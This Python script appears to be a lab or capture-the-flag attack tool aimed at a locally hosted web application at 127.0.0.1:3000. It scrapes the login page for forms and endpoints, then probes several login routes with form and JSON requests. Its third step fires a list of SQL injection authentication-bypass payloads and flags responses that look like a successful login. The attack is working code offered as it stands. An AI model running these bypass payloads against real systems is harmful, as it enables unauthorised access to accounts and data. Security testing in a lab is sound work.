import requests
import re
import json
from urllib.parse import urljoin, parse_qs

BASE_URL = "http://127.0.0.1:3000"
LOGIN_URL = f"{BASE_URL}/login"

def fetch_page(url):
    try:
        resp = requests.get(url, timeout=5)
        return resp.status_code, resp.headers, resp.text
    except Exception as e:
        print(f"[!] Error fetching {url}: {e}")
        return None, {}, ""

print("=" * 60)
print("STEP 1: Fetching and analyzing login page")
print("=" * 60)

status, headers, content = fetch_page(LOGIN_URL)
print(f"Status Code: {status}")
print(f"Response Length: {len(content)} bytes")
print()

# Save raw HTML for inspection
with open("/tmp/login_raw.html", "w") as f:
    f.write(content)
print("[*] Raw login page saved to /tmp/login_raw.html")
print()

# Look for form-related tags without bs4
form_pattern = r'<form[^>]*action=["\']([^"\']*)["\'][^>]*>'
action_matches = re.findall(form_pattern, content)
print(f"Form action attributes found: {action_matches}")

# Look for input field names
input_pattern = r'name=["\']([^"\']*)["\']'
name_matches = re.findall(input_pattern, content)
print(f"Input field names found: {list(set(name_matches))}")

# Look for any API endpoints mentioned in the page
api_pattern = r'/api[^"\'\s]+|/auth[^"\'\s]+|/login[^"\'\s]+'
api_matches = re.findall(api_pattern, content)
print(f"Potential API endpoints: {list(set(api_matches))}")
print()

# Look for any JavaScript that might handle auth
js_pattern = r'<script[^>]*>(.*?)</script>'
scripts = re.findall(js_pattern, content, re.DOTALL | re.IGNORECASE)
if scripts:
    print(f"[*] Found {len(scripts)} script blocks")
    # Look for fetch/AJAX calls
    ajax_pattern = r'fetch\(["\']([^"\']+)["\']'
    fetch_urls = []
    for script in scripts:
        urls = re.findall(ajax_pattern, script)
        fetch_urls.extend(urls)
    if fetch_urls:
        print(f"[*] Fetch/AJAX URLs: {list(set(fetch_urls))}")

print()
print("=" * 60)
print("STEP 2: Testing authentication via POST requests")
print("=" * 60)

# Common login endpoints to test
endpoints_to_test = [
    "/login",
    "/api/login",
    "/auth/login",
    "/api/auth/login",
]

# Test different auth mechanisms
for endpoint in endpoints_to_test:
    url = f"{BASE_URL}{endpoint}"
    print(f"\n[!] Testing POST to: {url}")
    
    # Try form-data format
    data_form = {"username": "admin", "password": "test123"}
    try:
        resp = requests.post(url, data=data_form, timeout=5)
        print(f"  Form-data: Status={resp.status_code}, Len={len(resp.text)}")
        if resp.status_code != 200 or len(resp.text) < 100:
            print(f"    Response: {resp.text[:200]}")
    except Exception as e:
        print(f"  Form-data Error: {e}")
    
    # Try JSON format
    data_json = json.dumps(data_form)
    try:
        headers_json = {"Content-Type": "application/json"}
        resp = requests.post(url, data=data_json, headers=headers_json, timeout=5)
        print(f"  JSON: Status={resp.status_code}, Len={len(resp.text)}")
        if resp.status_code != 200 or len(resp.text) < 100:
            print(f"    Response: {resp.text[:200]}")
    except Exception as e:
        print(f"  JSON Error: {e}")

print()
print("=" * 60)
print("STEP 3: Testing SQL Injection on login endpoint")
print("=" * 60)

# Test if we can find differential responses
baseline_payloads = [
    ("admin", "wrongpassword"),
    ("nonexistent_user@x.com", "wrongpass"),
]

sqli_payloads = [
    ("' or '1'='1", "dummy"),
    ("' OR '1'='1", "dummy"),
    ("admin'--", "dummy"),
    ("' or 1=1--", "x"),
    ("' #", "x"),
]

print("\n[!] Baseline requests (should fail):")
for user, pwd in baseline_payloads:
    resp = requests.post(f"{BASE_URL}/login", data={"username": user, "password": pwd}, timeout=5)
    print(f"  User '{user}' - Status: {resp.status_code}, Len: {len(resp.text)}")

print("\n[!] SQL Injection attempts:")
for user, pwd in sqli_payloads:
    resp = requests.post(f"{BASE_URL}/login", data={"username": user, "password": pwd}, timeout=5)
    print(f"  User '{user}' - Status: {resp.status_code}, Len: {len(resp.text)}")
    # Check for login success indicators
    if resp.text.lower().find('dashboard') > -1 or resp.text.lower().find('welcome') > -1 or resp.text.lower().find('hello') > -1:
        print(f"  [!] POSSIBLE SUCCESS - Response snippet: {resp.text[:300]}")

print("\n[*] Analysis complete")
